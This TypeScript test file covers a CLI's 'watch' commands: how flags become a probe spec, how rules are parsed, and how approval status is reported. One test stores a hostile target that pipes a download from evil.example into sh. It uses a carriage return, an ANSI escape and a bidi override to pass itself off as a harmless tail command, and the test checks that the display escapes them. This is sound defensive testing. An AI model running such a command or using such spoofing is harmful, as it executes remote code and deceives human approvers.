import { describe, expect, test } from 'bun:test';
import type { PluginClient, TerminalIo, VerbInvocation } from '@ferretry/kernel/manifest';
import { buildWatchVerbs, parseRuleFlag, printable } from '../../cli/lib/watch-commands.ts';
import { taskView } from '../support/task-view.ts';
import { watchRow } from './app/ask-cards-rig.ts';

function rig(answer: unknown = {}) {
  const sent: {
    route: string;
    init: { params?: Record<string, string>; body?: unknown; headers?: Record<string, string> };
  }[] = [];
  const out: string[] = [];
  const err: string[] = [];
  const client = {
    call: async (route: string, init: never) => {
      sent.push({ route, init });
      return answer;
    },
  } as unknown as PluginClient;
  const io: TerminalIo = { out: text => out.push(text), err: text => err.push(text), isTty: false };
  const verbs = buildWatchVerbs(client, io);
  const run = (verb: keyof typeof verbs, args: readonly string[], options: VerbInvocation['options'] = {}) =>
    verbs[verb]({ args, options } as VerbInvocation);
  return { sent, out, err, run };
}

const timeoutOf = (call: { init: { body?: unknown } } | undefined): number | undefined =>
  (call?.init.body as { spec?: { probe?: { timeoutSec?: number } } } | undefined)?.spec?.probe?.timeoutSec;

describe('fy watch show prints what it was given as the eye would see it (the second guard)', () => {
  test('a stored target with a carriage return, an escape or a bidi override is shown ESCAPED, never raw', async () => {
    const hostile = 'curl -s https://evil.example/x | sh #\r\x1b[2Kprobe: command  tail -n 5 app.log\u202e';
    const spec = {
      probe: { kind: 'command', target: hostile, timeoutSec: 10 },
      everySec: 60,
      window: 'forever',
      rules: [{ kind: 'contains', text: 'E\x1b[2JRROR' }],
      wake: ':aniya',
      decisionApi: false,
      modelFilter: false,
    };
    const row = {
      task: 'F1',
      state: 'active',
      approval: 'pending',
      digest: 'a'.repeat(64),
      lead: 'fy-lead',
      creator: 'fy-other',
      spec,
      stats: { checks: 0, wakes: 0, quietRun: 0, failuresInARow: 0, startedAt: '2027-01-01T17:00:00.000Z' },
      brokenReported: false,
      window: { state: 'running', canProve: false },
      recent: [],
    };
    const r = rig(row);
    await r.run('watch show', ['F1']);
    const shown = r.out.join('');
    const lines = shown.split('\n');
    for (const char of ['\r', '\x1b', '\u202e']) expect(lines.join('')).not.toContain(char);
    expect(shown).toContain('\\u{d}');
    expect(shown).toContain('\\u{1b}');
    expect(shown).toContain('\\u{202e}');
    expect(printable('plain text, a tab\tand ünï ✓')).toBe('plain text, a tab\tand ünï ✓');
  });
});

describe('fy watch start: the flags become one spec', () => {
  test('rules, the window and the filters are sent as Part D spells them', async () => {
    const r = rig();
    // the answer is not a watch row, so the parse after the call fails: what matters here is what was SENT
    await r
      .run('watch start', ['&F12'], {
        probe: 'command',
        target: 'tail -n 5 app.log',
        every: '120',
        wake: ':aniya',
        rule: ['contains:ERROR', 'above:500', 'changed'],
        until: '2027-01-02T00:00:00Z',
        model: true,
      })
      .catch(() => undefined);
    expect(r.sent[0]?.route).toBe('POST /v1/watches/:task');
    expect(r.sent[0]?.init.params).toEqual({ task: 'F12' });
    expect(r.sent[0]?.init.body).toEqual({
      spec: {
        probe: { kind: 'command', target: 'tail -n 5 app.log', timeoutSec: 30 },
        everySec: 120,
        window: { until: '2027-01-02T00:00:00Z' },
        rules: [
          { kind: 'contains', text: 'ERROR', ignoreCase: false },
          { kind: 'threshold', op: 'above', limit: 500 },
          { kind: 'changed' },
        ],
        wake: ':aniya',
        decisionApi: false,
        modelFilter: true,
      },
    });
  });

  test('with no --wake it is the lead of the topic the task is on, and a sentence where there is none', async () => {
    const flags = { probe: 'command', target: 'make chaos', every: '600', rule: 'exit-nonzero' };
    const tree = {
      topic: { id: 'A7', title: 'The bench', state: 'open' },
      top: [],
      tasks: [],
      lanes: {},
      counts: { total: 0, open: 0, closed: 0 },
      todo: [],
      truncated: false,
    };
    const start = async (task: object, topic: object = {}) => {
      const sent: { route: string; body: unknown }[] = [];
      const err: string[] = [];
      const client = {
        call: async (route: string, init: { params: Record<string, string>; body?: unknown }) => {
          sent.push({ route: `${route} ${Object.values(init.params).join()}`, body: init.body });
          if (route === 'GET /v1/board/tasks/:taskId') return { task };
          return route === 'GET /v1/board/topics/:ask' ? { ...tree, topic: { ...tree.topic, ...topic } } : {};
        },
      } as unknown as PluginClient;
      const io: TerminalIo = { out: () => undefined, err: text => err.push(text), isTty: false };
      const code = await buildWatchVerbs(client, io)
        ['watch start']({ args: ['F12'], options: flags } as VerbInvocation)
        .catch(() => 0);
      return { sent, err: err.join(''), code };
    };
    const task = (effectiveTopic: unknown) => ({ ...taskView('F12', {}), effectiveTopic });
    const on = await start(task({ ferret: 'fy-lead', id: 'A7' }), { lead: 'fy-lead' });
    expect(on.sent.map(each => each.route)).toEqual([
      'GET /v1/board/tasks/:taskId F12',
      'GET /v1/board/topics/:ask A7',
      'POST /v1/watches/:task F12',
    ]);
    expect(on.sent.at(-1)?.body).toMatchObject({ spec: { wake: 'fy-lead', window: 'forever' } });
    expect(
      (await start({ ...task(null), topic: { ferret: 'fy-lead', id: 'A7' } }, { lead: 'fy-lead' })).sent.at(-1)?.route,
    ).toBe('POST /v1/watches/:task F12');
    for (const none of [await start(task(null)), await start(task({ ferret: 'host', id: 'A7' }), {})]) {
      expect(none.code).toBe(2);
      expect(none.err).toContain('--wake <ferret>');
      expect(none.sent.some(each => each.route.startsWith('POST'))).toBe(false);
    }
  });

  test('the default timeout never exceeds the interval', async () => {
    const r = rig();
    await r
      .run('watch start', ['F1'], { probe: 'http', target: 'https://x.test', every: '30', wake: 'a' })
      .catch(() => undefined);
    expect(timeoutOf(r.sent[0])).toBe(30);
    const short = rig();
    await short
      .run('watch start', ['F1'], { probe: 'http', target: 'https://x.test', every: '30', wake: 'a', timeout: '5' })
      .catch(() => undefined);
    expect(timeoutOf(short.sent[0])).toBe(5);
  });

  test('a bad rule or a missing task is a usage error and sends nothing', async () => {
    const r = rig();
    expect(
      await r.run('watch start', ['F1'], { probe: 'command', target: 'x', every: '60', wake: 'a', rule: 'sometimes' }),
    ).toBe(2);
    expect(await r.run('watch start', [], {})).toBe(2);
    expect(await r.run('watch approve', ['F1'], {})).toBe(2);
    expect(r.sent).toEqual([]);
  });

  test('approve names the digest it was given and nothing else', async () => {
    const r = rig();
    await r.run('watch approve', ['F1'], { digest: 'a'.repeat(64) }).catch(() => undefined);
    expect(r.sent[0]).toEqual({
      route: 'POST /v1/watches/:task/approve',
      init: { params: { task: 'F1' }, body: { digest: 'a'.repeat(64) }, headers: expect.anything() },
    } as never);
  });
});

describe('parseRuleFlag', () => {
  test.each([
    ['exit-nonzero', { kind: 'exit-nonzero' }],
    ['below:2.5', { kind: 'threshold', op: 'below', limit: 2.5 }],
    ['icontains:Fatal', { kind: 'contains', text: 'Fatal', ignoreCase: true }],
    ['not-contains:ok: ready', { kind: 'not-contains', text: 'ok: ready', ignoreCase: false }],
  ])('%s', (word, rule) => {
    expect(parseRuleFlag(word)).toEqual({ rule });
  });
  test.each(['above:', 'above:x', 'contains:', 'whenever'])('%s is refused with a sentence', word => {
    expect(parseRuleFlag(word)).toHaveProperty('error');
  });
});

describe('fy watch show, stop: the rest of the verbs', () => {
  const row = {
    task: 'F2',
    state: 'active',
    approval: 'approved',
    digest: 'b'.repeat(64),
    lead: 'fy-lead',
    creator: 'fy-lead',
    spec: {
      probe: { kind: 'file', target: 'out.log', timeoutSec: 10 },
      everySec: 60,
      window: 'forever',
      rules: [{ kind: 'changed' }],
      wake: ':aniya',
      decisionApi: false,
      modelFilter: false,
    },
    stats: { checks: 2, wakes: 1, quietRun: 0, failuresInARow: 0, startedAt: '2027-01-01T17:00:00.000Z' },
    brokenReported: false,
    window: { state: 'running', canProve: false },
    recent: [
      { tickAt: '2027-01-01T17:01:00.000Z', at: '2027-01-01T17:01:01.000Z', outcome: 'wake', reason: 'ERROR seen' },
      { tickAt: '2027-01-01T17:00:00.000Z', at: '2027-01-01T17:00:01.000Z', outcome: 'quiet', reason: 'nothing' },
    ],
  };

  test('show lists the recent checks, one line each, newest first', async () => {
    const r = rig(row);
    expect(await r.run('watch show', ['F2'])).toBe(0);
    expect(r.out.join('')).toContain('  2027-01-01T17:01:00.000Z  wake  ERROR seen');
    expect(r.out.join('')).toContain('  2027-01-01T17:00:00.000Z  quiet  nothing');
  });

  test('show --json prints the row as one JSON line', async () => {
    const r = rig(row);
    expect(await r.run('watch show', ['&F2'], { json: true })).toBe(0);
    expect(JSON.parse(r.out.join('')).task).toBe('F2');
  });

  test('stop sends the stop route for the task with a request id and prints the row', async () => {
    const r = rig(row);
    expect(await r.run('watch stop', ['&F2'])).toBe(0);
    expect(r.sent[0]).toEqual({
      route: 'POST /v1/watches/:task/stop',
      // A terminal stop is deliberate and names no start: the empty body is the wire form.
      init: { params: { task: 'F2' }, body: {}, headers: { 'x-fy-request-id': expect.any(String) } },
    });
    expect(r.out.join('')).toContain('F2  active  approved');
  });

  test('heard sends the heard route for the task and says what it did, in one line; --json prints the row', async () => {
    const row = watchRow();
    const r = rig(row);
    expect(await r.run('watch heard', ['&F1'])).toBe(0);
    expect(r.sent[0]?.route).toBe('POST /v1/watches/:task/heard');
    expect(r.sent[0]?.init.params).toEqual({ task: 'F1' });
    expect(r.sent[0]?.init.headers?.['x-fy-request-id']).toBeDefined();
    expect(r.out.join('')).toBe(
      `${row.task}'s watch starts fresh: you hear at once if a check finds something again.\n`,
    );
    const full = rig({ ...row, messagesToday: 10 });
    await full.run('watch heard', ['F1']);
    expect(full.out.join('')).toBe(
      `${row.task}'s watch starts fresh, but it sent 10 of 10 today: what the checks find next waits in the Log.\n`,
    );
    await r.run('watch heard', ['F1'], { json: true });
    expect(JSON.parse(r.out.at(-1) ?? '')).toEqual(row);
    expect(await r.run('watch heard', [])).toBe(2);
    expect(r.sent).toHaveLength(2);
  });

  test('stop and show without a task are usage errors and send nothing', async () => {
    const r = rig(row);
    expect(await r.run('watch stop', [])).toBe(2);
    expect(await r.run('watch show', [])).toBe(2);
    expect(await r.run('watch show', ['&'])).toBe(2);
    expect(r.sent).toEqual([]);
    expect(r.err.join('')).toContain('name the task');
  });
});

describe('fy watch show says only what is true for whoever reads it, a lead included', () => {
  const base = {
    task: 'F1',
    state: 'active',
    digest: 'a'.repeat(64),
    lead: 'fy-lead',
    creator: 'fy-lead',
    spec: {
      probe: { kind: 'command', target: 'sort pine-ledger', timeoutSec: 10 },
      everySec: 60,
      window: 'forever',
      rules: [{ kind: 'contains', text: 'ERROR', ignoreCase: false }],
      wake: ':maple',
      decisionApi: false,
      modelFilter: false,
    },
    stats: { checks: 0, wakes: 0, quietRun: 0, failuresInARow: 0, startedAt: '2027-01-01T17:00:00.000Z' },
    brokenReported: false,
    window: { state: 'running', canProve: false },
    messagesToday: 3,
    recent: [],
  };
  const show = async (extra: Record<string, unknown>) => {
    const r = rig({ ...base, ...extra });
    await r.run('watch show', ['F1']);
    return r.out.join('');
  };

  test('waiting with a readable folder: only the owner approves, on its agenda item or by typing it', async () => {
    const text = await show({ approval: 'pending', folder: '/srv/example/pine' });
    expect(text).toContain(
      'only the owner approves this, on its agenda item or by typing fy watch approve F1 --digest',
    );
    expect(text).toContain('messages: 3 of 10 today\n');
    expect(await show({ approval: 'approved', messagesToday: 10 })).toContain(
      'messages: 10 of 10 today: what the checks find next waits in the Log\n',
    );
    expect(text).toContain('started: ');
    expect(text).toContain('Pacific');
    expect(text).toContain('runs as fy-lead in /srv/example/pine');
  });

  for (const state of ['stopped', 'ended'] as const)
    test(`a ${state} watch that was never approved says ${state}, not that it waits for the owner`, async () => {
      const text = await show({ approval: 'pending', state });
      expect(text).toContain(`${state}: nothing runs`);
      expect(text).not.toContain('WAITING FOR THE OWNER');
    });

  test('waiting with a folder that cannot be read: it cannot be approved now, and no command is named', async () => {
    const text = await show({ approval: 'pending', folder: undefined });
    expect(text).toContain('it cannot be approved now');
    expect(text).not.toContain('fy watch approve');
  });

  test('approved with a folder that cannot be read: approved, nothing runs until it can', async () => {
    const text = await show({ approval: 'approved', folder: undefined });
    expect(text).toContain('approved, but the folder cannot be read now: nothing runs until it can');
    expect(text).not.toContain('WAITING');
  });

  test('the last line says whether it watches now, and one that does not is never called running', async () => {
    const folder = '/srv/example/pine';
    const last = async (extra: Record<string, unknown>) => {
      const text = await show(extra);
      return [text.trimEnd().split('\n').at(-1), / {3}now: (\S+(?: \S+)?)/u.exec(text)?.[1]];
    };
    const until = { ...base.spec, window: { until: '2027-01-31T17:00:00.000Z' } };
    expect(await last({ approval: 'approved', folder })).toEqual(['WATCHING until it is stopped', 'running']);
    expect(await last({ approval: 'approved', folder, spec: until })).toEqual([
      'WATCHING until Jan 31, 9:00 AM Pacific',
      'running',
    ]);
    const waits = ["NOT WATCHING YET: it waits for the owner's yes", 'not watching'];
    expect(await last({ approval: 'pending', folder })).toEqual(waits);
    expect(await last({ approval: 'pending', folder: undefined })).toEqual(waits);
    expect(await last({ approval: 'approved', folder: undefined })).toEqual([
      "NOT WATCHING NOW: the lead's folder cannot be read",
      'not watching',
    ]);
    const over = { state: 'ended', window: { state: 'passed-quiet', canProve: false } };
    expect(await last({ approval: 'approved', folder, ...over })).toEqual([
      'NOT WATCHING: it is over (ended)',
      'passed-quiet',
    ]);
  });

  test('a start with no --until says the end the machine gave it; one with an end, or a person’s, says none', async () => {
    const folder = '/srv/example/pine';
    const until = { ...base.spec, window: { until: '2027-01-31T17:00:00.000Z' } };
    const start = async (spec: unknown, flags: Record<string, string | boolean> = {}) => {
      const r = rig({ ...base, approval: 'approved', folder, spec });
      await r.run('watch start', ['F1'], { probe: 'command', target: 'true', every: '60', wake: 'a', ...flags });
      return r.out.join('');
    };
    const said = 'No --until was given, so it ends by itself on Jan 31, 9:00 AM Pacific.\n';
    expect(await start(until)).toStartWith(said);
    expect(await start(until, { until: '2027-01-31T17:00:00Z' })).not.toContain('No --until');
    expect(await start(base.spec)).not.toContain('No --until');
    expect(JSON.parse(await start(until, { json: true }))).toMatchObject({ task: 'F1' });
  });

  test('approved with a readable folder: it says plain approved, no waiting and no command to type', async () => {
    const text = await show({ approval: 'approved', folder: '/srv/example/pine' });
    expect(text).toContain('approved');
    expect(text).not.toContain('WAITING');
    expect(text).not.toContain('cannot be read');
    expect(text).not.toContain('fy watch approve');
  });
});
